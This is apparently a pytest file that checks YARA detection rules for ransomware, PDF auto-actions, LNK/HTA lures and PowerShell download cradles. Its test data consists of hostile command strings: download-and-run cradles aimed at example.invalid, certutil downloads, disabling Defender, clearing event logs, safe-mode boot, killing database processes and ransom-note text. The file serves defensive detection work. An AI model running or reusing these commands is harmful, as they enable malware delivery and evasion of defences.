"""33.4: a test for each public YARA rule that no test named. For each rule,
an inert synthetic input that has every part of its condition matches, and a
near miss without one part does not. These pin the current thresholds
(benign-corpus questions are owner items M29, M32, S-Y1-4).
Domains are reserved (.invalid); nothing here runs."""

from pathlib import Path

import pytest

from detectors.yara_engine import YARA_AVAILABLE, YaraEngine
from tests.b1_examples import HARMFUL
from tests.test_yara_encryptor_rules import CASES as ENCRYPTORS

pytestmark = pytest.mark.skipif(not YARA_AVAILABLE, reason="yara-python not installed")
RULES = Path(__file__).resolve().parent.parent / "rules"

ONION = "a" * 56 + ".onion"
LNK_HEADER = b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 68
ONE_HEADER = bytes.fromhex("e4525c7b8cd8a74d") + b"\x00" * 24
FDSO = bytes.fromhex("e716e3bd65261145a4c48d4d0b7a9eac")
EXTENSIONS = b" ".join(e.encode() for e in (
    ".docx", ".xlsx", ".pptx", ".pdf", ".jpg", ".sql", ".mdb", ".pst", ".vmdk", ".vhdx",
    ".bak", ".accdb"))
ENCRYPTOR = EXTENSIONS + b" CryptEncrypt CryptGenRandom FindFirstFileW FindNextFileW decrypt readme"

CASES = {
    "PDF_AutoLaunch_Action": (
        b"%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>",
        b"%PDF-1.4\n1 0 obj << /Names << /JavaScript 2 0 R >> >>"),         # no /OpenAction, /AA
    "Ransomware_Stops_Services_And_Processes": (
        b"net stop sqlwriter & taskkill /f /im sqlservr.exe /im mysqld.exe /im winword.exe "
        b"/im excel.exe /im outlook.exe",
        b"taskkill /f /im sqlservr.exe /im mysqld.exe /im winword.exe /im excel.exe"),  # 4 targets
    "Ransomware_Safe_Mode_Boot": (
        b"bcdedit /set {default} safeboot minimal",
        b"bcdedit /set {default} bootmenupolicy legacy"),
    "Event_Log_Clearing": (
        b"wevtutil cl security",
        b"wevtutil qe security /c:5 /f:text"),                             # a query
    "Ransomware_Encryptor_Target_Extensions": (
        b"MZ" + b"\x00" * 62 + ENCRYPTOR,
        b"ZM" + b"\x00" * 62 + ENCRYPTOR),                                # not an executable
    "Ransom_Note_Tor_Negotiation": (
        f"Files encrypted. Install Tor Browser, open {ONION}, quote your ID to decrypt.".encode(),
        f"Files encrypted. Open {ONION}, quote your ID to decrypt.".encode()),  # no Tor mention
    "LNK_Shortcut_Runs_Script_Host": (
        LNK_HEADER + "powershell -w hidden iex $a".encode("utf-16le"),
        LNK_HEADER + "powershell -w hidden -File a.ps1".encode("utf-16le")),   # CR-54: an administrator's
    "HTA_Application_With_Script_Execution": (
        b'<hta:application id="a"/><script>new ActiveXObject("WScript.Shell").Run("x")</script>',
        b'<html><script>new ActiveXObject("WScript.Shell").Run("x")</script></html>'),
    "Script_Encoder_Encoded_Block": (
        b"<script>#@~^AQAAAA==W@#@&AAAAAA==^#~@</script>",
        b"<script>#@~^AQA==</script>"),                                    # too short
    "OneNote_Embedded_Script_Or_Program": (
        ONE_HEADER + FDSO + b"\x00" * 16 + b"invoice.hta",
        b"\x00" * 32 + FDSO + b"\x00" * 16 + b"invoice.hta"),             # not a .one section
    "LOLBin_Download_Command": (
        b"certutil -urlcache -split -f http://example.invalid/a.bin a.bin",
        b"certutil -hashfile a.bin SHA256"),
    "PowerShell_Defender_Tampering": (
        b"Set-MpPreference -DisableRealtimeMonitoring $true",
        b"Get-MpPreference | Select-Object DisableRealtimeMonitoring"),
    "Crypto_Ransom_Extortion_Combo": (
        b"Your files are encrypted. Send the payment in bitcoin within 48 hours or the key is "
        b"lost forever.",
        b"Files are encrypted. Send the payment in bitcoin within 48 hours or the key is "
        b"lost forever."),                                                 # not addressed to "your"
    "PowerShell_Download_Cradle": (
        b"powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString("
        b"'http://example.invalid/a')\"",
        b"powershell (New-Object Net.WebClient).DownloadFile('http://example.invalid/a.jpg', 'a.jpg')"),
}


@pytest.fixture(scope="module")
def engine():
    return YaraEngine(rules_dir=str(RULES))


def _rules(engine, tmp_path, data):
    p = tmp_path / "sample.bin"
    p.write_bytes(data)
    return {m.rule for m in engine.scan_file(str(p)).matches}


@pytest.mark.parametrize("rule", sorted(CASES))
def test_the_rule_fires_on_every_part_of_its_condition(engine, tmp_path, rule):
    assert rule in _rules(engine, tmp_path, CASES[rule][0])


@pytest.mark.parametrize("rule", sorted(CASES))
def test_a_near_miss_does_not_fire(engine, tmp_path, rule):
    assert rule not in _rules(engine, tmp_path, CASES[rule][1])


URL = "'http://example.invalid/a'"


@pytest.mark.parametrize("text", [
    f"powershell IEX (New-Object Net.WebClient).DownloadString({URL})",
    f"powershell -c \"(New-Object Net.WebClient).DownloadString({URL}) | iex\"",
    f"powershell iex(Invoke-WebRequest {URL}).Content",
    f"#powershell\r\n$c = (New-Object Net.WebClient).DownloadString({URL})\r\niex $c",
    "powershell iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('eA==')))",
    f"powershell -WindowStyle Hidden -c Invoke-WebRequest {URL} -OutFile a.jpg",
    f"powershell -nop -w hidden -c (New-Object Net.WebClient).DownloadFile({URL}, 'a.jpg')",
    f"powershell -c \"(New-Object Net.WebClient).DownloadFile({URL},'%TEMP%\\a.exe');Start-Process '%TEMP%\\a.exe'\"",
    f"powershell (New-Object Net.WebClient).DownloadFile({URL},'a.exe');start a.exe",
    f"powershell (New-Object Net.WebClient).DownloadFile({URL},$p); & $p",
    f"cmd /c powershell \"(New-Object Net.WebClient).DownloadFile({URL}, '%TEMP%\\a.exe')\" & %TEMP%\\a.exe",
    f"s = \"powershell (New-Object Net.WebClient).DownloadFile({URL},'a.exe')\" & _\r\n  \";Invoke-Item a.exe\"",
])
@pytest.mark.parametrize("encoding", ["ascii", "utf-16-le"])
def test_a_cradle_runs_what_it_downloads(engine, tmp_path, text, encoding):
    assert "PowerShell_Download_Cradle" in _rules(engine, tmp_path, text.encode(encoding))


@pytest.mark.parametrize("text", [
    # CR-52: "powershell" and a download somewhere in a file run nothing
    f"# PowerShell: a QR code as a picture\n$w = New-Object Net.WebClient\n$w.DownloadFile({URL}, 'a.jpg')\n'done'",
    f"powershell $list = [xml](New-Object Net.WebClient).DownloadString({URL}); $list.root.Call",
    "PowerShell module\nMock Invoke-WebRequest { }\n$bytes = [Convert]::FromBase64String($hash)",
    "powershell " + "Get-Item iex " + "x " * 300 + f"DownloadString({URL})",        # too far away
    f"powershell Invoke-WebRequest {URL} -OutFile a.jpg; pixiexplorer; Restart-Process",
    # how ordinary software says it is installed; the script and web layers look at it
    f"To install it: powershell -c \"irm {URL} | iex\"",
])
def test_a_download_alone_is_no_cradle(engine, tmp_path, text):
    assert "PowerShell_Download_Cradle" not in _rules(engine, tmp_path, text.encode())


@pytest.mark.parametrize("text", [
    b"/OpenAction << /S /JavaScript >>", b"/AA << /O 5 0 R >> /JS (x)", b"/AA<</O 5 0 R>>/JS(x)",
    b"/AA 5 0 R /JS 7 0 R", b"/AA\r\n<< /O 5 0 R >> /JS <FEFF>", b"/AA%x\n<< >> /JS%x\n(y)",
    b"/OpenAction 5 0 R /Launch"], ids=range(7))
def test_what_a_pdf_does_by_itself_is_seen_however_it_is_written(engine, tmp_path, text):
    assert "PDF_AutoLaunch_Action" in _rules(engine, tmp_path, b"%PDF-1.7\n1 0 obj << " + text)


@pytest.mark.parametrize("text", [
    b"Idv/wA0Yq7/AAL5I/6l7TP+kO3/AOaMVd/gXy R+R/JSsGXy/poY",        # Apple's cursor.pdf
    b"P/G//AAXjlM8fUNsZ973B&#xA;S+UPLa6a7/JS8JQBTP8t", b"x/AA/9aX/JS/8t=", b"x/AA\n8aXz/JS\n9t+8 "],
    ids=range(4))
def test_letters_of_a_picture_are_no_action_of_a_pdf(engine, tmp_path, text):
    assert "PDF_AutoLaunch_Action" not in _rules(engine, tmp_path, b"%PDF-1.6\n" + text)


WORDS = "DownloadString DownloadData Invoke-WebRequest FromBase64String DownloadFile powershell"
COMMANDS = [
    f"powershell -w hidden -c \"$a=(New-Object Net.WebClient).DownloadString({URL});&([scriptblock]::Create($a))\"",
    f"powershell -c \"(New-Object Net.WebClient).DownloadString({URL})|iex\"",
    f"powershell (New-Object Net.WebClient).DownloadFile({URL},$p); Start-Process $p",
    f"powershell (New-Object Net.WebClient).DownloadFile({URL},'a.exe')",
]


@pytest.mark.parametrize("command", COMMANDS, ids=["hidden", "iex", "start", "program"])
@pytest.mark.parametrize("words", [
    WORDS, WORDS + " -w hidden", WORDS + " iex", WORDS + " start-process", WORDS + " .exe'"],
    ids=["downloads", "hidden", "iex", "start", "program"])
def test_words_in_front_of_a_cradle_do_not_hide_it(engine, tmp_path, command, words):
    """CR-117: 31 copies of the words in a comment were enough, only the first 30 were looked at."""
    comment = "".join(f"# {w}\n" + "-" * 600 + "\n" for w in words.split(" ") * 31)
    assert "PowerShell_Download_Cradle" in _rules(engine, tmp_path, (comment + command).encode())


# CR-123: the size in KiB above which each of these rules did not look. Filler costs an attacker nothing.
SIZES = {
    "Internet_Shortcut_Remote_Payload": 64, "Search_MS_Remote_WebDAV_Location": 5120, "MSC_Console_Runs_Script_Or_Command": 10240,
    "ClickFix_Paste_And_Run_Lure": 5120, "ESXi_VM_Shutdown_Before_Encryption": 20480, "Ransomware_Safe_Mode_Boot": 5120,
    "Ransom_Note_Tor_Negotiation": 1024, "Data_Theft_Extortion_Note": 1024, "PowerShell_Recursive_File_Encryption": 2048,
    "Python_Recursive_File_Encryption": 5120, "WSH_Script_File_Encryption": 2048,
}
SAMPLES = {**{rule: data for rule, _, data in HARMFUL}, **{rule: data for rule, (data, _) in {**CASES, **ENCRYPTORS}.items()},
           "Ransomware_Safe_Mode_Boot": rb"reg add HKLM\SYSTEM\CurrentControlSet\Control\SafeBoot\Network\a /f & shutdown /r /t 0"}


@pytest.mark.parametrize("rule", SIZES)
def test_filler_does_not_switch_a_rule_off(engine, tmp_path, rule):
    data = SAMPLES[rule] if isinstance(SAMPLES[rule], bytes) else SAMPLES[rule].encode()
    assert rule in _rules(engine, tmp_path, data)
    assert rule in _rules(engine, tmp_path, data + b"\n" + b"#" * 1024 * (SIZES[rule] + 1))


def test_every_public_rule_has_a_test():
    names = {line.split()[1] for p in RULES.glob("*.yar")
             for line in p.read_text(encoding="utf-8").splitlines() if line.startswith("rule ")}
    tests = Path(__file__).parent
    named = {n for n in names
             if any(n in t.read_text(encoding="utf-8") for t in tests.glob("test_*.py"))}
    assert names - named == set()


@pytest.mark.parametrize("encoding", ["ascii", "utf-16-le"])
@pytest.mark.parametrize("address,valid", [
    ("1" + "a" * 39, False), ("1" + "a" * 33, False),
    ("1BoatSLRHtKNngkdXEeobR76b53LETtpyT", True),
    ("1BoatSLRHtKNngkdXEeobR76b53LETtpyX", False),
    ("bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq", True),
    ("bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdx", False),
    ("BC1QW508D6QEJXTDG4Y5R3ZARVARY0C5XW7KV8F3T4", True),
], ids=["revision", "identifier", "legacy", "bad-legacy", "segwit", "bad-segwit", "uppercase"])
def test_payment_requires_a_checksummed_address(engine, tmp_path, encoding, address, valid):
    data = ("Send bitcoin to wallet " + address).encode(encoding)
    assert ("Bitcoin_Address_With_Payment_Context" in _rules(engine, tmp_path, data)) is valid


def test_separate_topics_are_not_one_demand(engine, tmp_path):
    gap = b"other material " * 1500
    text = gap.join([b"Your data is encrypted", b"Payment deadline", b"Decrypt using your key: "])
    rule = "Crypto_Ransom_Extortion_Combo"
    assert rule not in _rules(engine, tmp_path, text)
    assert rule in _rules(engine, tmp_path, text + gap + CASES[rule][0])


@pytest.mark.parametrize("data", [
    b"PowerShell -EncodedCommand" + b" " * 3000 + b"FromBase64String",
    rb"powershell /FromBase64String\('x'\)/ String.raw`(?:Invoke-Expression|iex|other)`",
], ids=["separate-options", "pattern"])
def test_command_names_in_reference_material(engine, tmp_path, data):
    assert "PowerShell_Download_Cradle" not in _rules(engine, tmp_path, data)


def test_sponsorship_and_payment_processors_are_not_a_demand(engine, tmp_path):
    data = b"Send feedback. Sponsor this project via PayPal or Bitcoin: 1BoatSLRHtKNngkdXEeobR76b53LETtpyT"
    assert "Bitcoin_Address_With_Payment_Context" not in _rules(engine, tmp_path, data)


def test_a_fractional_payment_and_a_second_valid_candidate(engine, tmp_path):
    payment = b"Send 0.2 bitcoin " + b"1" * 29 + b" or 1BoatSLRHtKNngkdXEeobR76b53LETtpyT"
    assert "Bitcoin_Address_With_Payment_Context" in _rules(engine, tmp_path, payment)


@pytest.mark.parametrize("ending,valid", [("zk5jj0", True), ("h2y7hd", False)])
def test_version_one_payment_needs_bech32m(engine, tmp_path, ending, valid):
    # BIP 350 test vectors, including a checksum from the wrong variant.
    prefix = "bc1p0xlxvlhemja6c4dqv22uapctqupfhlxm9h8z3k2e72q4k9hcz7vq"
    text = "Bitcoin wallet " + prefix + ending
    result = engine.scan_file(str(tmp_path / "receipt"), data=text.encode())
    assert ("Bitcoin_Address_With_Payment_Context" in {m.rule for m in result.matches}) is valid
    assert prefix not in str(result.as_dict())
